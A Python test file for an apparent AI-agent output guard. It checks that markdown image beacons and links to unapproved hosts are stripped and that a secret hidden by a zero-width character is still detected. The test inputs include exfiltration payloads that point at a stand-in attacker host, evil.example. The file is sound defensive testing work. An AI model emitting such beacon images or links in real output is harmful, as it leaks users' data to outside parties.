"""Tests for pre-output markdown image neutralization, link checks, and DLP."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta

from jiminee.checks.dlp import sanitize_output
from jiminee.core.models import DestinationKind, Grant, RuleId, ToolName


def _grant() -> Grant:
    return Grant(
        principal="user",
        allowed_tools=frozenset({ToolName("read_record")}),
        allowed_destinations={DestinationKind.URL: frozenset({"https://company.example/docs/q3"})},
        max_calls=10,
        max_writes=0,
        max_external=0,
        max_judge_calls=0,
        expires_at=datetime(2026, 12, 2, 13, 0, tzinfo=UTC) + timedelta(hours=1),
    )


def test_sanitize_output_neutralizes_images_and_unallowed_links() -> None:
    text = (
        "Summary ![beacon](https://evil.example/leak?x=1) "
        "and [docs](https://company.example/docs/q3/) "
        "plus [steal](https://evil.example/drop)."
    )
    res = sanitize_output(text, _grant())
    assert res.stripped_images == 1
    assert "![beacon]" not in res.sanitized_text
    assert "[blocked-image:beacon]" in res.sanitized_text
    assert "https://company.example/docs/q3/" in res.sanitized_text
    assert "https://evil.example/drop" in res.blocked_links
    assert RuleId("DLP-OUT-001") in res.rule_ids


def test_sanitize_output_detects_secrets_after_unicode_cleaning() -> None:
    hidden_secret = "Here is key sk-\u200b1234567890abcdef1234"
    res = sanitize_output(hidden_secret, _grant())
    assert "openai_key" in res.dlp_findings
    assert RuleId("DLP-OUT-001") in res.rule_ids
